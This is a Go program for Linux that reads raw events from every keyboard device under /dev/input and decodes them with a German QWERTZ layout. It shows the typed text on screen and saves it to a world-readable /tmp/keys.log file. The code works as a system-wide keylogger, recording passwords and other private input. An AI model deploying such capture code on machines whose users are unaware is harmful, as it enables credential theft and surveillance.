package main

import (
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"strings"
)

type inputEvent struct {
	inputType  int
	inputCode  int
	inputValue int
}

const (
	keyBackspace  = 14
	keyTab        = 15
	keyEnter      = 28
	keyLeftShift  = 42
	keyRightShift = 54
	keyCapsLock   = 58
	keyRightAlt   = 100
	keyDelete     = 111
)

var (
	shiftPressed   bool
	altGrPressed   bool
	capsLockActive bool
)

func contains(items []string, value string) bool {
	for _, item := range items {
		if item == value {
			return true
		}
	}
	return false
}

func findKeyboardEvents() ([]string, error) {
	basePath := "/dev/input/by-path"
	entries, err := os.ReadDir(basePath)
	paths := make([]string, 0)
	if err != nil {
		return paths, fmt.Errorf("could not read %s: %w", basePath, err)
	}

	for _, entry := range entries {
		name := entry.Name()
		if !strings.Contains(name, "kbd") && !strings.Contains(name, "keyboard") {
			continue
		}

		fullPath := filepath.Join(basePath, name)
		target, err := os.Readlink(fullPath)
		if err != nil {
			continue
		}

		eventPath := filepath.Join("/dev/input", filepath.Base(target))
		if !contains(paths, eventPath) {
			paths = append(paths, eventPath)
		}
	}

	if len(paths) == 0 {
		return paths, fmt.Errorf("no keyboard event found in %s", basePath)
	}
	return paths, nil
}

func readKeyboard(path string, events chan<- inputEvent) {
	file, err := os.Open(path)
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error opening keyboard device:", err)
		os.Exit(2)
	}
	defer file.Close()

	buffer := make([]byte, 24)
	for {
		if _, err := file.Read(buffer); err != nil {
			fmt.Fprintln(os.Stderr, "Error reading input event:", err)
			return
		}

		event := inputEvent{
			inputType:  int(binary.LittleEndian.Uint16(buffer[16:18])),
			inputCode:  int(binary.LittleEndian.Uint16(buffer[18:20])),
			inputValue: int(binary.LittleEndian.Uint32(buffer[20:24])),
		}

		if event.inputType == 1 {
			events <- event
		}
	}
}

// for QWERTZ keyboards, see
func keyToText(code int) string {
	normal := map[int]string{
		// Row1 (numbers)
		41: "^", 2: "1", 3: "2", 4: "3", 5: "4", 6: "5", 7: "6", 8: "7", 9: "8", 10: "9", 11: "0", 12: "ß", 13: "´",

		// Row2
		16: "q", 17: "w", 18: "e", 19: "r", 20: "t", 21: "z", 22: "u", 23: "i", 24: "o", 25: "p", 26: "ü", 27: "+",

		// Row3
		30: "a", 31: "s", 32: "d", 33: "f", 34: "g", 35: "h", 36: "j", 37: "k", 38: "l", 39: "ö", 40: "ä", 43: "#",

		// Row4
		86: "<", 44: "y", 45: "x", 46: "c", 47: "v", 48: "b", 49: "n", 50: "m", 51: ",", 52: ".", 53: "-",

		// Space
		57: " ",
	}

	shift := map[int]string{
		// Row1: ° ! " § $ % & / ( ) = ? `
		41: "°", 2: "!", 3: "\"", 4: "§", 5: "$", 6: "%", 7: "&", 8: "/", 9: "(", 10: ")", 11: "=", 12: "?", 13: "`",

		// Row2
		26: "Ü", 27: "*",

		// Row3
		39: "Ö", 40: "Ä", 43: "'",

		// Row4
		86: ">", 51: ";", 52: ":", 53: "_",
	}

	altGr := map[int]string{
		// Row1
		3: "²", 4: "³", 8: "{", 9: "[", 10: "]", 11: "}", 12: "\\",

		// Row2
		16: "@", 18: "€", 27: "~",

		// Row4
		86: "|",
	}

	if altGrPressed {
		return altGr[code]
	}

	if text, ok := shift[code]; ok && shiftPressed {
		return text
	}

	text := normal[code]
	if len(text) == 1 && text[0] >= 'a' && text[0] <= 'z' {
		if shiftPressed != capsLockActive {
			return strings.ToUpper(text)
		}
	}
	return text
}

func redraw(text []rune) {
	fmt.Print("\033[H\033[2J")
	fmt.Print(string(text))
}

func writeLog(path string, text []rune) {
	if err := os.WriteFile(path, []byte(string(text)), 0644); err != nil {
		fmt.Fprintln(os.Stderr, "Cannot write log file:", err)
	}
}

func main() {
	paths, err := findKeyboardEvents()
	if err != nil {
		fmt.Fprintln(os.Stderr, "Error while trying to find the keyboard event:", err)
		os.Exit(1)
	}

	events := make(chan inputEvent)
	for _, path := range paths {
		go readKeyboard(path, events)
	}

	logFilePath := "/tmp/keys.log"
	text := make([]rune, 0)
	redraw(text)

	for event := range events {
		switch event.inputCode {
		case keyLeftShift, keyRightShift:
			shiftPressed = event.inputValue > 0
			continue
		case keyRightAlt:
			altGrPressed = event.inputValue > 0
			continue
		case keyCapsLock:
			if event.inputValue == 1 {
				capsLockActive = !capsLockActive
			}
			continue
		}

		if event.inputValue != 1 && event.inputValue != 2 {
			continue
		}

		switch event.inputCode {
		case keyBackspace, keyDelete:
			if len(text) > 0 && text[len(text)-1] != '\n' {
				text = text[:len(text)-1]
			}
		case keyEnter, keyTab:
			if len(text) == 0 || text[len(text)-1] != '\n' {
				text = append(text, '\n')
			}
		default:
			if value := keyToText(event.inputCode); value != "" {
				text = append(text, []rune(value)...)
			}
		}

		writeLog(logFilePath, text)
		redraw(text)
	}
}
